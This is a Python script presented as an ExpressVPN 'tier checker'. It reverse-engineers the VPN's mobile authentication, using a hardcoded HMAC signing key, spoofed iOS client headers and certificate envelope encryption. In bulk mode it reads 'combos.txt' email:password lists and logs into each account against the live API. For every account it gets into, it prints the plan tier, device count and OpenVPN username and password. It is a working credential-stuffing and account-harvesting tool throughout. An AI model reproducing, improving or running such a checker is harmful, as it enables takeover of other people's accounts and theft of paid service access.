#!/usr/bin/env python3
"""
ExpressVPN tier checker.

Authenticates with the mobile API, fetches the subscription receipt from the
SRS endpoint, decodes the JWT, and maps the entitlements to a plan tier
(Basic / Advanced / Express Pro).

Usage:
    python tier_check.py                        # prompts
    python tier_check.py email password         # inline
    python tier_check.py -f combos.txt          # bulk file
"""

import base64
import gzip
import hashlib
import hmac
import io
import json
import os
import sys
import warnings

import requests
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

# Suppress the TripleDES deprecation warning (cosmetic)
warnings.filterwarnings("ignore")

# CERT_B64 lives in main.py; importing keeps us in sync with the working checker
from main import CERT_B64


# ─── constants ──────────────────────────────────────────────────────────────
HMAC_KEY_STR = "@~y{T4]wfJMA},qG}06rDO{f0<kYEwYWX'K)-GOyB^exg;K_k-J7j%$)L@[2me3~"
CLIENT_VERSION = "11.5.2"
OS_NAME = "ios"
OS_VERSION = "14.4"
USER_AGENT_1 = "xvclient/v21.21.0 (ios; 14.4) ui/11.5.2"
SIG_SUFFIX = "91c776e"
MOBILE_BASE = "https://www.expressapisv2.net"
SRS_URL = "https://cp.expressapisv2.net/srs2/subscription_receipts"

# ANSI colours
C_RESET = "\033[0m"
C_RED = "\033[31m"
C_GREEN = "\033[32m"
C_YELLOW = "\033[33m"
C_CYAN = "\033[36m"
C_PURPLE = "\033[35m"
C_BOLD = "\033[1m"
C_DIM = "\033[2m"


# ─── crypto helpers ─────────────────────────────────────────────────────────
def _rand_bytes(n: int) -> bytes:
    return os.urandom(n)


def _generate_install_id() -> str:
    hex_chars = "0123456789abcdef"
    return "".join(hex_chars[b % 16] for b in _rand_bytes(64))


def _compute_hmac(data: bytes) -> str:
    return base64.b64encode(
        hmac.new(HMAC_KEY_STR.encode(), data, hashlib.sha1).digest()
    ).decode()


def _gzip_compress(data: bytes) -> bytes:
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb") as w:
        w.write(data)
    return buf.getvalue()


def _aes_decrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
    if not data or len(data) % 16 != 0:
        raise ValueError(f"bad data length: {len(data)}")
    d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    out = d.update(data) + d.finalize()
    pad = out[-1]
    if pad == 0 or pad > 16:
        raise ValueError(f"invalid padding: {pad}")
    return out[:-pad]


# ─── ASN.1 / DER (envelope encryption) ──────────────────────────────────────
def _build_tlv(tag_class: int, tag: int, compound: bool, content: bytes) -> bytes:
    tb = (tag_class << 6) | (tag & 0x1F) | (0x20 if compound else 0)
    n = len(content)
    if n < 128:
        lb = bytes([n])
    elif n < 256:
        lb = bytes([0x81, n])
    elif n < 65536:
        lb = bytes([0x82, (n >> 8) & 0xFF, n & 0xFF])
    else:
        lb = bytes([0x83, (n >> 16) & 0xFF, (n >> 8) & 0xFF, n & 0xFF])
    return bytes([tb]) + lb + content


def _build_seq(c: bytes) -> bytes: return _build_tlv(0, 16, True, c)
def _build_set(c: bytes) -> bytes: return _build_tlv(0, 17, True, c)
def _build_octet(d: bytes) -> bytes: return _build_tlv(0, 4, False, d)
def _build_null() -> bytes: return b"\x05\x00"


def _build_int(n: int) -> bytes:
    if n == 0:
        return b"\x02\x01\x00"
    if n < 0:
        raise ValueError("negative ints not supported")
    ln = (n.bit_length() + 7) // 8
    return b"\x02" + bytes([ln]) + n.to_bytes(ln, "big")


def _encode_oid(oid_str: str) -> bytes:
    parts = [int(x) for x in oid_str.split(".")]
    body = bytes([parts[0] * 40 + parts[1]])
    for p in parts[2:]:
        if p < 128:
            body += bytes([p])
        else:
            enc = []
            while p > 0:
                enc.append(p & 0x7F)
                p >>= 7
            enc.reverse()
            for i in range(len(enc) - 1):
                enc[i] |= 0x80
            body += bytes(enc)
    return _build_tlv(0, 6, False, body)


def _build_big_int(n: int) -> bytes:
    if n == 0:
        return b"\x02\x01\x00"
    ln = (n.bit_length() + 7) // 8
    raw = n.to_bytes(ln, "big", signed=False)
    if raw[0] & 0x80:
        raw = b"\x00" + raw
    return b"\x02" + bytes([len(raw)]) + raw


def _envelope_encrypt(input_data: bytes, cert_der: bytes) -> bytes:
    cert = x509.load_der_x509_certificate(cert_der)
    pub = cert.public_key()
    ck = _rand_bytes(24)
    iv = _rand_bytes(8)

    pad = 8 - len(input_data) % 8
    if pad == 0:
        pad = 8
    padded = input_data + bytes([pad]) * pad

    e = Cipher(algorithms.TripleDES(ck), modes.CBC(iv)).encryptor()
    enc_content = e.update(padded) + e.finalize()
    enc_key = pub.encrypt(ck, padding.PKCS1v15())

    iss_ser = _build_seq(cert.issuer.public_bytes() + _build_big_int(cert.serial_number))
    rsa_alg = _build_seq(_encode_oid("1.2.840.113549.1.1.1") + _build_null())
    ktri = _build_seq(_build_int(0) + iss_ser + rsa_alg + _build_octet(enc_key))
    des_alg = _build_seq(_encode_oid("1.2.840.113549.3.7") + _build_octet(iv))
    eci = _build_seq(_encode_oid("1.2.840.113549.1.7.1") + des_alg
                     + _build_tlv(2, 0, False, enc_content))
    ev = _build_seq(_build_int(0) + _build_set(ktri) + eci)
    return _build_seq(_encode_oid("1.2.840.113549.1.7.3") + _build_tlv(2, 0, True, ev))


# ─── mobile auth ────────────────────────────────────────────────────────────
def mobile_auth(email: str, password: str):
    """Return (access_token, creds_dict) or (None, None)."""
    cert_der = base64.b64decode("".join(CERT_B64.split()))
    install_id = _generate_install_id()
    aes_key = _rand_bytes(16)
    aes_iv = _rand_bytes(16)

    payload = json.dumps({
        "email": email,
        "iv": base64.b64encode(aes_iv).decode(),
        "key": base64.b64encode(aes_key).decode(),
        "password": password,
    }).encode()

    encrypted = _envelope_encrypt(_gzip_compress(payload), cert_der)

    query = (f"client_version={CLIENT_VERSION}&installation_id={install_id}"
             f"&os_name={OS_NAME}&os_version={OS_VERSION}")
    h_sig = _compute_hmac(f"POST /apis/v2/credentials?{query}".encode())
    b_sig = _compute_hmac(encrypted)

    try:
        r = requests.post(
            f"{MOBILE_BASE}/apis/v2/credentials?{query}",
            data=encrypted,
            headers={
                "User-Agent": USER_AGENT_1,
                "Content-Type": "application/octet-stream",
                "X-Body-Compression": "gzip",
                "X-Signature": f"2 {h_sig} {SIG_SUFFIX}",
                "X-Body-Signature": f"2 {b_sig} {SIG_SUFFIX}",
                "Accept-Language": "en",
                "Expect": "",
            },
            timeout=30,
        )
    except requests.RequestException:
        return None, None

    if r.status_code != 200:
        return None, None

    try:
        creds = json.loads(_aes_decrypt(r.content, aes_key, aes_iv))
    except Exception:
        return None, None

    token = creds.get("access_token")
    if not token:
        return None, None
    return token, creds


# ─── subscription receipt + JWT ─────────────────────────────────────────────
def _decode_jwt(token: str) -> dict:
    """Decode JWT payload without signature verification."""
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT")
    payload_b64 = parts[1] + "=" * (-len(parts[1]) % 4)
    return json.loads(base64.urlsafe_b64decode(payload_b64))


def fetch_receipt(access_token: str) -> dict | None:
    """Fetch the subscription receipt JWT payload for the given token."""
    try:
        r = requests.post(
            SRS_URL,
            headers={
                "Authorization": f"Bearer {access_token}",
                "Accept": "application/json",
                "Content-Type": "application/json",
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0.0.0 Safari/537.36"
                ),
                "X-Client-App-Version": "12.0.0",
                "X-Client-OS": "Windows",
                "X-Client-Device-Model": "Browser Extension",
            },
            json={},
            timeout=30,
        )
    except requests.RequestException:
        return None

    if r.status_code != 200:
        return None

    try:
        srts = r.json().get("srts", [])
    except Exception:
        return None

    if not srts:
        return None

    srt = srts[0].get("srt")
    if not srt:
        return None

    try:
        return _decode_jwt(srt)
    except Exception:
        return None


# ─── entitlement → tier mapping ─────────────────────────────────────────────
def tier_from_entitlements(ents: dict) -> str:
    """
    Map the ExpressVPN JWT 'entitlements' object to a plan tier.

    Basic    → Lite Protection only (malware / ads / adult site blockers)
    Advanced → + tracker blocker + ExpressKeys (password manager) + themes
    Pro      → + dedicated IP + data removal / AI features
    """
    keys = set(ents.keys())

    # Express Pro: dedicated IP is exclusive to Pro
    if any(k == "xv.dip" or k.startswith("xv.dip.") for k in keys):
        return "Express Pro"
    if keys & {"xv.dr", "xv.data_removal", "xv.ai"}:
        return "Express Pro"

    # Advanced: tracker blocker AND password manager
    if "xv.blk.trks" in keys and "xv.keys" in keys:
        return "Advanced"

    # Basic: at least one Lite Protection blocker present
    if keys & {"xv.blk.mal", "xv.blk.ads", "xv.blk.adlt"}:
        return "Basic"

    # VPN entitlement without any blockers → likely trial or stripped plan
    if "xv.vpn" in keys:
        return "Trial / Limited"

    return "Unknown"


# ─── high-level check ───────────────────────────────────────────────────────
def check_tier(email: str, password: str) -> dict:
    """
    Returns a dict:
      {
        "ok": bool,
        "tier": str,
        "ovpn_user": str,
        "ovpn_pass": str,
        "device_count": int | None,
        "entitlements": dict,
        "error": str | None,
      }
    """
    result = {
        "ok": False,
        "tier": "Unknown",
        "ovpn_user": "",
        "ovpn_pass": "",
        "device_count": None,
        "entitlements": {},
        "error": None,
    }

    token, creds = mobile_auth(email, password)
    if not token:
        result["error"] = "authentication failed (bad credentials or rate limited)"
        return result

    result["ovpn_user"] = creds.get("ovpn_username", "")
    result["ovpn_pass"] = creds.get("ovpn_password", "")

    claims = fetch_receipt(token)
    if not claims:
        result["error"] = "could not fetch subscription receipt"
        return result

    ents = claims.get("entitlements", {})
    result["entitlements"] = ents
    result["tier"] = tier_from_entitlements(ents)

    vpn = ents.get("xv.vpn", {})
    if isinstance(vpn, dict) and isinstance(vpn.get("c"), int):
        result["device_count"] = vpn["c"]

    result["ok"] = True
    return result


# ─── pretty printer ─────────────────────────────────────────────────────────
def _tier_colour(tier: str) -> str:
    return {
        "Basic": C_CYAN,
        "Advanced": C_GREEN,
        "Express Pro": C_PURPLE,
    }.get(tier, C_YELLOW)


def print_result(email: str, r: dict) -> None:
    if not r["ok"]:
        print(f"{C_RED}[FAIL]{C_RESET} {email}  {C_DIM}({r['error']}){C_RESET}")
        return

    colour = _tier_colour(r["tier"])
    print(f"{colour}{C_BOLD}[{r['tier'].upper()}]{C_RESET}  {email}")
    print(f"         OVPN user  : {r['ovpn_user']}")
    print(f"         OVPN pass  : {r['ovpn_pass']}")
    if r["device_count"] is not None:
        print(f"         Devices    : {r['device_count']}")

    feats = []
    ents = r["entitlements"]
    if "xv.blk.mal" in ents:  feats.append("malware-blocker")
    if "xv.blk.ads" in ents:  feats.append("ad-blocker")
    if "xv.blk.adlt" in ents: feats.append("adult-blocker")
    if "xv.blk.trks" in ents: feats.append("tracker-blocker")
    if "xv.keys" in ents:     feats.append("expresskeys")
    if "xv.themes" in ents:   feats.append("themes")
    if any(k.startswith("xv.dip") for k in ents): feats.append("dedicated-ip")
    if feats:
        print(f"         Features   : {', '.join(feats)}")


# ─── CLI ────────────────────────────────────────────────────────────────────
def _run_single(email: str, password: str) -> None:
    print(f"{C_DIM}Checking {email}…{C_RESET}")
    r = check_tier(email, password)
    print_result(email, r)


def _run_file(path: str) -> None:
    if not os.path.isfile(path):
        print(f"{C_RED}File not found: {path}{C_RESET}")
        return
    combos = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if line and ":" in line:
                combos.append(line)
    print(f"{C_CYAN}Loaded {len(combos)} combo(s) from {path}{C_RESET}\n")
    for combo in combos:
        email, password = combo.split(":", 1)
        _run_single(email.strip(), password.strip())
        print()


def main() -> None:
    args = sys.argv[1:]

    if args and args[0] == "-f":
        if len(args) < 2:
            print("Usage: python tier_check.py -f combos.txt")
            return
        _run_file(args[1])
        return

    if len(args) >= 2:
        _run_single(args[0], args[1])
        return

    email = input("Email    : ").strip()
    password = input("Password : ").strip()
    print()
    _run_single(email, password)


if __name__ == "__main__":
    main()